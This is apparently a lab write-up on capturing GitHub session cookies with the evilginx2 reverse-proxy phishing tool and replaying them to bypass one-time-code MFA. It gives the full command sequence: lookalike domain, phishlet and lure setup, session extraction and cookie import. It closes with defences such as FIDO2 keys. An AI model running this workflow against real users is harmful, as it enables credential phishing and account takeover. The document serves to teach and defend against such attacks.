# GitHub MFA Session Capture &amp; Security Analysis: Technical Documentation

A technical documentation guide detailing Multi-Factor Authentication (MFA) session token capture, laboratory environment configuration, session replay analysis, and defensive engineering.

---

## 1\. Executive Summary &amp; Overview

Multi-Factor Authentication (MFA) is designed to verify user identity across multiple distinct factors (such as primary passwords and secondary one-time passcodes). However, traditional OTP-based 2FA mechanisms remain vulnerable to **Adversary-in-the-Middle (AiTM)** authentication proxy techniques. In an AiTM security scenario, an authentication proxy intercepts communication between the end user and the legitimate service provider (such as GitHub), allowing session tokens to be captured upon successful user authentication.

This technical guide documents the step-by-step laboratory workflow for capturing and analyzing GitHub session tokens during an AiTM demonstration, highlighting why origin-bound authentication standards (such as FIDO2 and WebAuthn) are essential for modern credential defense.

&gt; **Educational &amp; Research Note**: This documentation is strictly for authorized educational research, security testing, and defensive engineering within isolated laboratory environments.

---

## 2\. Environment Setup &amp; Prerequisites

To replicate this laboratory analysis, ensure your environment meets the following baseline criteria:

### Base Operating System

* **OS**: Kali Linux (rolling distribution)
* **Privileges**: `sudo` administrative access

### Software Requirements

* Reverse Proxy Security Framework (`evilginx2`)
* Mozilla Firefox (with **Cookie Editor** extension installed)
* Text editor (`nano` or `vim`)

### System Package Update

```
sudo apt update &amp;&amp; sudo apt upgrade -y

```

---

## 3\. Proxy Framework Setup &amp; Configuration

### Step 1: Install &amp; Launch Framework

Install the security framework and launch developer mode:

```
sudo apt update &amp;&amp; sudo apt install evilginx2 -y
sudo evilginx2 -developer

```

&gt; 📷 **Screenshot Placeholder 1**: *Terminal window showing framework launch in developer mode.* *(Insert screenshot showing terminal output after starting developer mode)*

### Step 2: Configure Domain &amp; Loopback IP

Define the base domain and point the local listener to your loopback address (`127.0.0.1`):

```
config domain login-account.com
config ip 127.0.0.1

```

### Step 3: Target Service Profile Binding

Bind the target profile (`github`) to the configured domain and enable the profile:

```
phishlet hostname github login-account.com
phishlet enable github

```

---

## 4\. Local DNS Resolution Setup (/etc/hosts)

For local lab verification, update `/etc/hosts` to map the target domain and API endpoints to your loopback interface (`127.0.0.1`).

1. Open `/etc/hosts` in `nano`:  
```  
sudo nano /etc/hosts  
```
2. Add the following records:  
```
127.0.0.1   login-account.com
127.0.0.1   api.login-account.com
127.0.0.1   github.login-account.com

```
3. Save (`Ctrl+O`, `Enter`) and exit (`Ctrl+X`).

&gt; 📷 **Screenshot Placeholder 2**: *Editing /etc/hosts file with nano to map custom-domain.local to 127.0.0.1.*

---

## 5\. Target Link Generation &amp; Workflow

### Step 1: Generate Access Link

Create a target access link to route test traffic through the local proxy:

```
lures create github
lures get-url 0

```

*Generated Target Link:* `https://login-account.com/auth/login?id=0`

### Step 2: Target User Authentication Flow

1. Target opens the generated link in Firefox.
2. If prompted by local SSL certificate warnings, click **Advanced** \-&gt; **Proceed to Site**.
3. Target enters primary credentials (username and password) and completes the 2FA/OTP prompt.

&gt; *Target user entering GitHub authentication details on proxied login page.*

<img width="956" height="426" alt="image" src="https://github.com/user-attachments/assets/49cc272f-d38e-46b5-acb8-48393b528ce6" />

<img width="947" height="426" alt="image" src="https://github.com/user-attachments/assets/71fede52-19be-4c41-a9d9-20a903bec946" />

<img width="953" height="419" alt="image" src="https://github.com/user-attachments/assets/52045dce-8b5d-4d12-995b-f6dea8a2e66e" />


---

## 6\. Session Token Interception &amp; Extraction

Once authentication completes, the proxy records the active session tokens.

### Step 1: Inspect Captured Sessions

Execute the `sessions` command inside the framework prompt:

```
sessions

```

&gt; 📷 **Screenshot Placeholder 4**: *Terminal output displaying captured sessions with Session ID and captured tokens.*



### Step 2: Extract Cookie Payload

To view the captured session cookies for Session ID `0`:

```
sessions 0

```

Copy the JSON-formatted cookie payload containing authentication tokens (such as `user_session`, `dotcom_user`, and `logged_in`).

---

## 7\. Session Replay &amp; MFA Analysis

To demonstrate session token reuse, the extracted cookies are imported into a clean browser instance without re-entering credentials or OTP codes.

### Step 1: Reset Browser Session State

1. Open Firefox on the analyst workstation.
2. Navigate to `https://github.com/login`.
3. Open browser developer settings and clear existing cookies for `github.com`.

### Step 2: Import Captured Session Tokens

1. Open the **Cookie Editor** extension in Firefox.
2. Click **Import**.
3. Paste the captured JSON cookie string from Step 6.
4. Click **Import / Save**.

&gt; 📷 **Screenshot Placeholder 5**: *Pasting JSON cookie data into Cookie Editor extension.*

### Step 3: Refresh &amp; Account Access Verification

Refresh the browser tab (`F5`). The browser transmits the imported session cookies, successfully granting access to the authenticated user profile (`test2026`) without requiring username, password, or MFA input.

&gt; 📷 **Screenshot Placeholder 6**: *GitHub dashboard successfully accessed via imported session tokens.*

---

## 8\. Security Countermeasures &amp; Defensive Engineering

To protect organizational accounts against AiTM session proxy attacks, implement the following security engineering controls:

1. **Deploy FIDO2 / WebAuthn Hardware Keys**: Physical security keys bind cryptographic authentication assertions directly to the verified origin domain (`origin-bound`), preventing proxies from relaying authentication responses.
2. **Implement Certificate Transparency &amp; Domain Monitoring**: Continuously scan for newly registered lookalike domains and unauthorized SSL certificate requests.
3. **Enforce Conditional Access &amp; MDM Device Policies**: Require devices to be domain-joined and compliant before accepting session establishment.
4. **Configure Automated Session Revocation**: Monitor for sudden changes in client IP addresses or User-Agent signatures during an active session and trigger automatic token revocation.

---

## 9\. Technical Reference Summary

| Technical Phase      | Command / Action                    | Primary Objective                      |
| -------------------- | ----------------------------------- | -------------------------------------- |
| **Framework Init**   | `sudo evilginx2 -developer`         | Launch local proxy framework           |
| **Domain Config**    | `config domain custom-domain.local` | Set base demonstration domain          |
| **Phishlet Enable**  | `phishlet hostname github`          | Activate GitHub service profile        |
| **Link Creation**    | `lures get-url 0`                   | Generate entry URL                     |
| **Token Extraction** | `sessions 0`                        | Export captured session cookies        |
| **Session Replay**   | Cookie Editor -&gt; Import             | Import session tokens to verify bypass |
